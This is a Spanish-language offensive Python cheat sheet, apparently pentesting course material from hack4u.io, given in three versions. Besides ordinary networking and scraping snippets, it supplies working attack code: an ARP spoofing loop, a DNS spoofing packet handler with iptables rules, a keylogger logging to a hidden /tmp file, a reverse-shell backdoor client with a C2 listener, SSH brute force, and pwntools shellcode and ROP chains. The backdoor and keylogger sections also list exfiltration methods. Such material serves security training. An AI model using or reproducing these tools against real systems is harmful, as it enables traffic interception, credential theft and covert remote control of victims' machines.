# Cheatsheet — Python

> 13 conceptos de Python — hack4u.io

---

# Versión A — Lista

- **Python Sockets** — Programación de red a bajo nivel para crear conexiones TCP/UDP personalizadas
- **Requests y HTTP** — Librería para realizar peticiones HTTP y automatizar interacciones web
- **Scapy** — Librería para manipulación y creación de paquetes de red a bajo nivel
- **Pwntools** — Framework de Python para desarrollo de exploits y CTFs (binary exploitation)
- **Web Scraping** — Extracción automatizada de datos de páginas web
- **Automatización ofensiva** — Creación de herramientas personalizadas de pentesting con Python
- **Threading y concurrencia** — Ejecución paralela de tareas para acelerar escáneres, fuzzers y herramientas de red
- **Manejo de archivos** — Lectura, escritura y manipulación de archivos para procesamiento de datos en scripts
- **Expresiones regulares en Python** — Módulo re para buscar, extraer y manipular patrones de texto en datos
- **ARP Spoofing** — Ataque de envenenamiento de tablas ARP para interceptar tráfico de red (Man-in-the-Middle)
- **DNS Spoofing** — Falsificación de respuestas DNS para redirigir dominios a IPs controladas por el atacante
- **Keylogger** — Programa que registra las pulsaciones de teclado para capturar credenciales y texto sensible
- **Backdoors y C2** — Puertas traseras y servidores de Command & Control para mantener acceso persistente

---

# Versión B — Completa

## Python Sockets

El módulo `socket` permite crear conexiones de red a bajo nivel. Es la base para construir escáneres, shells y sniffers personalizados.


### Cliente TCP

```python
import socket

s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
s.connect(('target', 80))
s.send(b'GET / HTTP/1.1\r\nHost: target\r\n\r\n')
respuesta = s.recv(4096)
print(respuesta.decode())
s.close()
```

### Servidor TCP (listener)

```python
import socket

s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
s.bind(('0.0.0.0', 4444))
s.listen(1)
conn, addr = s.accept()
print(f'Conexión de {addr}')
conn.send(b'Conectado\n')
s.close()
```

### Port Scanner básico

```python
import socket

def scan(ip, port):
    s = socket.socket()
    s.settimeout(1)
    result = s.connect_ex((ip, port))
    s.close()
    return result == 0

for port in range(1, 1001):
    if scan('target', port):
        print(f'Puerto {port} abierto')
```

### Paralelización
- `threading` — hilos para escanear múltiples puertos en paralelo
- `concurrent.futures.ThreadPoolExecutor` — pool de hilos más elegante

## Requests y HTTP

La librería `requests` simplifica las peticiones HTTP. Es fundamental para automatizar interacciones web, fuzzing y explotación de APIs.

### Peticiones básicas

```python
import requests

r = requests.get('http://target/page')
print(r.status_code, r.text)

r = requests.post('http://target/login', data={'username': 'admin', 'password': 'admin'})

r = requests.post('http://target/api', json={'key': 'value'})

r = requests.get(url, headers={'Authorization': 'Bearer TOKEN'})
```

### Sesiones (mantener cookies)

```python
s = requests.Session()
s.post('http://target/login', data={'user': 'admin', 'pass': 'admin'})
r = s.get('http://target/dashboard')
```

### Proxy (Burp Suite)

```python
proxies = {'http': 'http://127.0.0.1:8080', 'https': 'http://127.0.0.1:8080'}
r = requests.get(url, proxies=proxies, verify=False)
```

### Usos en pentesting
- Fuzzing de parámetros y directorios
- Automatizar fuerza bruta de login
- Explotar APIs REST
- Web scraping y extracción de datos

## Scapy

Scapy permite construir, enviar, capturar y analizar paquetes de red de cualquier protocolo. Es más flexible que Nmap para escaneos y ataques personalizados.

### ARP Scan

```python
from scapy.all import *

ans, unans = srp(Ether(dst='ff:ff:ff:ff:ff:ff')/ARP(pdst='192.168.1.0/24'),
                timeout=2, verbose=False)
for sent, received in ans:
    print(f'{received.psrc} -> {received.hwsrc}')
```

### SYN Scan

```python
ans, unans = sr(IP(dst='target')/TCP(dport=[80,443,22,21], flags='S'),
               timeout=2, verbose=False)
for sent, received in ans:
    if received.haslayer(TCP) and received[TCP].flags == 'SA':
        print(f'Puerto {received[TCP].sport} abierto')
```

### Sniffing

```python
def callback(pkt):
    if pkt.haslayer(DNS) and pkt[DNS].qr == 0:
        print(f'DNS Query: {pkt[DNSQR].qname.decode()}')

sniff(filter='udp port 53', prn=callback)
```

### Otros usos
- ARP Spoofing / Poisoning
- DNS Spoofing
- Traceroute personalizado
- Crafting de paquetes ICMP, TCP, UDP

## Pwntools

Pwntools es el framework estándar para binary exploitation en CTFs. Simplifica la interacción con binarios, creación de payloads y desarrollo de exploits.

### Conexiones

```python
from pwn import *

p = remote('target', 1337)
p = process('./vulnerable')

p.sendline(b'input')
p.recvline()
p.interactive()
```

### Packing de direcciones

```python
payload = p64(0x401234)
payload = p32(0x08041234)
addr = u64(data.ljust(8, b'\x00'))
```

### ROP Chains

```python
elf = ELF('./binary')
rop = ROP(elf)
rop.call('system', [next(elf.search(b'/bin/sh'))])
payload = b'A' * offset + rop.chain()
```

### Shellcode

```python
context.arch = 'amd64'
shellcode = asm(shellcraft.sh())
shellcode = asm(shellcraft.cat('/flag.txt'))
```

## Web Scraping

BeautifulSoup (HTML estático) y Selenium (JavaScript dinámico) para extraer datos web.

```python
import requests
from bs4 import BeautifulSoup

r = requests.get('http://target')
soup = BeautifulSoup(r.text, 'html.parser')
for link in soup.find_all('a', href=True):
    print(link['href'])
```

```python
from selenium import webdriver
from selenium.webdriver.common.by import By

driver = webdriver.Chrome()
driver.get('http://target')
driver.find_element(By.ID, 'username').send_keys('admin')
driver.find_element(By.ID, 'login-btn').click()
```

### Aplicaciones
- Extraer emails de páginas web
- Enumerar subdominios
- Descubrir endpoints de APIs
- Analizar tecnologías y versiones

## Automatización ofensiva

### Librerías esenciales
- `subprocess` — ejecutar comandos del sistema
- `os` — interacción con el sistema operativo
- `sys` — argumentos y configuración
- `paramiko` — conexiones SSH programáticas
- `impacket` — protocolos de red Windows
- `cryptography` — cifrado y descifrado

### Fuerza bruta SSH

```python
import paramiko

def ssh_brute(host, user, password):
    client = paramiko.SSHClient()
    client.set_missing_host_key_policy(paramiko.AutoAddPolicy())
    try:
        client.connect(host, username=user, password=password, timeout=3)
        print(f'[+] Credenciales: {user}:{password}')
        return True
    except paramiko.AuthenticationException:
        return False
    finally:
        client.close()
```

### Herramientas profesionales en Python
- `sqlmap` — inyección SQL automatizada
- `impacket` — secretsdump, psexec, smbclient
- `BloodHound` (ingestor) — mapeo de Active Directory
- `CrackMapExec` — post-explotación en redes Windows

## Threading y concurrencia

```python
import threading

hilos = []
for port in range(1, 1001):
    t = threading.Thread(target=escanear, args=('target', port))
    t.start()
    hilos.append(t)
for t in hilos:
    t.join()
```

```python
from concurrent.futures import ThreadPoolExecutor

with ThreadPoolExecutor(max_workers=50) as executor:
    executor.map(escanear, range(1, 65536))
```

### Semáforos y locks

```python
semaforo = threading.Semaphore(20)
lock = threading.Lock()

def tarea():
    with semaforo:
        pass

def mostrar(msg):
    with lock:
        print(msg)
```

## Manejo de archivos

```python
with open('wordlist.txt', 'r') as f:
    for linea in f:
        palabra = linea.strip()

with open('resultados.txt', 'w') as f:
    f.write('Puerto 80 abierto\n')

with open('exploit.bin', 'wb') as f:
    f.write(shellcode)
```

```python
import os
os.path.exists('/etc/passwd')
os.listdir('/tmp')
os.walk('/home')
os.path.getsize('archivo')
```

## Expresiones regulares en Python

Módulo re para buscar, extraer y manipular patrones de texto en datos.

---

El módulo `re` permite usar expresiones regulares para parsear output de herramientas, extraer datos de respuestas HTTP y validar formatos.

#### Funciones principales
```python
import re

ip = re.search(r'(\d{1,3}\.){3}\d{1,3}', texto)
ips = re.findall(r'(\d{1,3}\.){3}\d{1,3}', texto)
limpio = re.sub(r'\d+', 'X', texto)
partes = re.split(r'[,;\s]+', texto)
```

### Ejemplos en pentesting

```python
emails = re.findall(r'[\w.+-]+@[\w-]+\.[\w.]+', html)
urls = re.findall(r'https?://[^\s"<>]+', html)
hashes = re.findall(r'\b[a-f0-9]{32}\b', texto)
```

## ARP Spoofing

```python
from scapy.all import *
import time

def spoof(target_ip, target_mac, gateway_ip):
    pkt = ARP(op=2, pdst=target_ip, hwdst=target_mac, psrc=gateway_ip)
    send(pkt, verbose=False)

def restore(target_ip, target_mac, gateway_ip, gateway_mac):
    pkt = ARP(op=2, pdst=target_ip, hwdst=target_mac,
              psrc=gateway_ip, hwsrc=gateway_mac)
    send(pkt, count=4, verbose=False)

while True:
    spoof(victim_ip, victim_mac, gateway_ip)
    spoof(gateway_ip, gateway_mac, victim_ip)
    time.sleep(2)
```

### Requisito
```bash
echo 1 > /proc/sys/net/ipv4/ip_forward
```

### Impacto
- Capturar credenciales en tráfico no cifrado
- Combinado con DNS Spoofing → phishing transparente
- Interceptar y modificar tráfico en tiempo real

## DNS Spoofing

```python
from scapy.all import *
from netfilterqueue import NetfilterQueue

target_domains = {b'hack4u.io.': '192.168.1.100'}

def process_packet(packet):
    pkt = IP(packet.get_payload())
    if pkt.haslayer(DNSRR):
        qname = pkt[DNSQR].qname
        if qname in target_domains:
            pkt[DNS].an = DNSRR(rrname=qname,
                                rdata=target_domains[qname])
            pkt[DNS].ancount = 1
            del pkt[IP].len, pkt[IP].chksum
            del pkt[UDP].len, pkt[UDP].chksum
            packet.set_payload(bytes(pkt))
    packet.accept()
```

### iptables
```bash
iptables -I FORWARD -j NFQUEUE --queue-num 0
```

### Impacto
- Phishing transparente
- Captura de credenciales con páginas clon
- Distribución de malware desde dominios confiables

## Keylogger
Un keylogger captura todo lo tecleado en el sistema comprometido: contraseñas, mensajes, URLs. En pentesting se usa en post-explotación.


```python
from pynput.keyboard import Listener, Key
import datetime

log_file = '/tmp/.keylog'

def on_press(key):
    with open(log_file, 'a') as f:
        timestamp = datetime.datetime.now().strftime('%H:%M:%S')
        try:
            f.write(f'[{timestamp}] {key.char}')
        except AttributeError:
            if key == Key.space:
                f.write(' ')
            elif key == Key.enter:
                f.write('\n')
            else:
                f.write(f'[{key.name}]')

with Listener(on_press=on_press) as listener:
    listener.join()
```

Exfiltración
- Enviar logs por email con `smtplib`
- Enviar por HTTP a un servidor controlado
- Escribir en archivos ocultos

Mejoras

- Añadir nombre de ventana activa para contexto
- Captura de portapapeles
- Persistencia al reinicio
## Backdoors y C2

### Backdoor (cliente)

```python
import socket, subprocess, os

def connect(host, port):
    s = socket.socket()
    s.connect((host, port))
    while True:
        cmd = s.recv(1024).decode().strip()
        if cmd == 'quit':
            break
        if cmd.startswith('cd '):
            os.chdir(cmd[3:])
            s.send(b'OK\n')
        else:
            output = subprocess.run(cmd, shell=True,
                capture_output=True, text=True)
            result = output.stdout + output.stderr
            s.send(result.encode() or b'OK\n')
    s.close()
```

### C2 Server (atacante)
Un backdoor mantiene acceso a un sistema comprometido. El servidor C2 (Command & Control) gestiona múltiples backdoors de forma centralizada.

```python
import socket

s = socket.socket()
s.bind(('0.0.0.0', 4444))
s.listen(1)
conn, addr = s.accept()
print(f'Conexión de {addr}')

while True:
    cmd = input('shell> ')
    if cmd == 'quit':
        conn.send(b'quit')
        break
    conn.send(cmd.encode())
    print(conn.recv(4096).decode())
```

### Funcionalidades avanzadas
- Upload/download de archivos
- Captura de pantalla
- Keylogging integrado
- Persistencia (arranque automático)
- Comunicación cifrada (AES, SSL)
- Reconexión automática

---














____


# Versión C — Mixta

## Lista de conceptos

- **Python Sockets** — Programación de red a bajo nivel para crear conexiones TCP/UDP personalizadas
- **Requests y HTTP** — Librería para realizar peticiones HTTP y automatizar interacciones web
- **Scapy** — Librería para manipulación y creación de paquetes de red a bajo nivel
- **Pwntools** — Framework de Python para desarrollo de exploits y CTFs (binary exploitation)
- **Web Scraping** — Extracción automatizada de datos de páginas web
- **Automatización ofensiva** — Creación de herramientas personalizadas de pentesting con Python
- **Threading y concurrencia** — Ejecución paralela de tareas para acelerar escáneres, fuzzers y herramientas de red
- **Manejo de archivos** — Lectura, escritura y manipulación de archivos para procesamiento de datos en scripts
- **Expresiones regulares en Python** — Módulo re para buscar, extraer y manipular patrones de texto en datos
- **ARP Spoofing** — Ataque de envenenamiento de tablas ARP para interceptar tráfico de red (Man-in-the-Middle)
- **DNS Spoofing** — Falsificación de respuestas DNS para redirigir dominios a IPs controladas por el atacante
- **Keylogger** — Programa que registra las pulsaciones de teclado para capturar credenciales y texto sensible
- **Backdoors y C2** — Puertas traseras y servidores de Command & Control para mantener acceso persistente

---

## Python

### Python Sockets

El módulo `socket` permite crear conexiones de red a bajo nivel. Es la base para construir escáneres, shells y sniffers personalizados.

```python
import socket

s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
s.connect(('target', 80))
s.send(b'GET / HTTP/1.1\r\nHost: target\r\n\r\n')
respuesta = s.recv(4096)
print(respuesta.decode())
s.close()
```

```python
s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
s.bind(('0.0.0.0', 4444))
s.listen(1)
conn, addr = s.accept()
print(f'Conexión de {addr}')
conn.send(b'Conectado\n')
s.close()
```

### Requests y HTTP

```python
import requests

r = requests.get('http://target/page')
r = requests.post('http://target/login', data={'username': 'admin', 'password': 'admin'})
r = requests.post('http://target/api', json={'key': 'value'})
r = requests.get(url, headers={'Authorization': 'Bearer TOKEN'})
```

### Scapy

```python
from scapy.all import *

ans, unans = srp(Ether(dst='ff:ff:ff:ff:ff:ff')/ARP(pdst='192.168.1.0/24'),
                timeout=2, verbose=False)
for sent, received in ans:
    print(f'{received.psrc} -> {received.hwsrc}')
```

### Pwntools

```python
from pwn import *

p = remote('target', 1337)
p.sendline(b'input')
p.recvline()
p.interactive()

payload = p64(0x401234)
```

### Web Scraping

```python
import requests
from bs4 import BeautifulSoup

r = requests.get('http://target')
soup = BeautifulSoup(r.text, 'html.parser')
for link in soup.find_all('a', href=True):
    print(link['href'])
```

### Automatización ofensiva

Librerías clave: `subprocess`, `os`, `sys`, `paramiko`, `impacket`, `cryptography`, `pwntools`, `scapy`.

### Threading y concurrencia

```python
from concurrent.futures import ThreadPoolExecutor

with ThreadPoolExecutor(max_workers=50) as executor:
    executor.map(escanear, range(1, 65536))
```

### Manejo de archivos

```python
with open('wordlist.txt', 'r') as f:
    for linea in f:
        palabra = linea.strip()

with open('exploit.bin', 'wb') as f:
    f.write(shellcode)
```

### Expresiones regulares

```python
import re

ip = re.search(r'(\d{1,3}\.){3}\d{1,3}', texto)
emails = re.findall(r'[\w.+-]+@[\w-]+\.[\w.]+', html)
```

### ARP Spoofing
Ataque de envenenamiento de tablas ARP para interceptar tráfico de red (Man-in-the-Middle).

---

El ARP Spoofing envía paquetes ARP falsos para asociar nuestra MAC con la IP del gateway, redirigiendo todo el tráfico de la víctima a través de nosotros.

#### Implementación con Scapy
```python
from scapy.all import *

def spoof(target_ip, target_mac, gateway_ip):
    pkt = ARP(op=2, pdst=target_ip, hwdst=target_mac, psrc=gateway_ip)
    send(pkt, verbose=False)
```

### DNS Spoofing
alsificación de respuestas DNS para redirigir dominios a IPs controladas por el atacante.

---

El DNS Spoofing intercepta consultas DNS y responde con IPs falsas. Combinado con ARP Spoofing, permite redirigir tráfico de forma transparente.

#### Implementación con Scapy + NetfilterQueue
```python
from scapy.all import *
from netfilterqueue import NetfilterQueue

target_domains = {b'hack4u.io.': '192.168.1.100'}
```

### Keylogger
Programa que registra las pulsaciones de teclado para capturar credenciales y texto sensible.

---

Un keylogger captura todo lo tecleado en el sistema comprometido: contraseñas, mensajes, URLs. En pentesting se usa en post-explotación.

#### Implementación con pynput
```python
from pynput.keyboard import Listener, Key

def on_press(key):
    with open('/tmp/.keylog', 'a') as f:
        try:
            f.write(key.char)
        except AttributeError:
            if key == Key.space:
                f.write(' ')

with Listener(on_press=on_press) as listener:
    listener.join()
```

### Backdoors y C2
Puertas traseras y servidores de Command & Control para mantener acceso persistente.

---

Un backdoor mantiene acceso a un sistema comprometido. El servidor C2 (Command & Control) gestiona múltiples backdoors de forma centralizada.

#### Backdoor básico (cliente)
```python
import socket, subprocess, os

def connect(host, port):
    s = socket.socket()
    s.connect((host, port))
    while True:
        cmd = s.recv(1024).decode().strip()
        if cmd.startswith('cd '):
            os.chdir(cmd[3:])
        else:
            output = subprocess.run(cmd, shell=True,
                capture_output=True, text=True)
            s.send(output.stdout.encode() or b'OK\n')
    s.close()
```
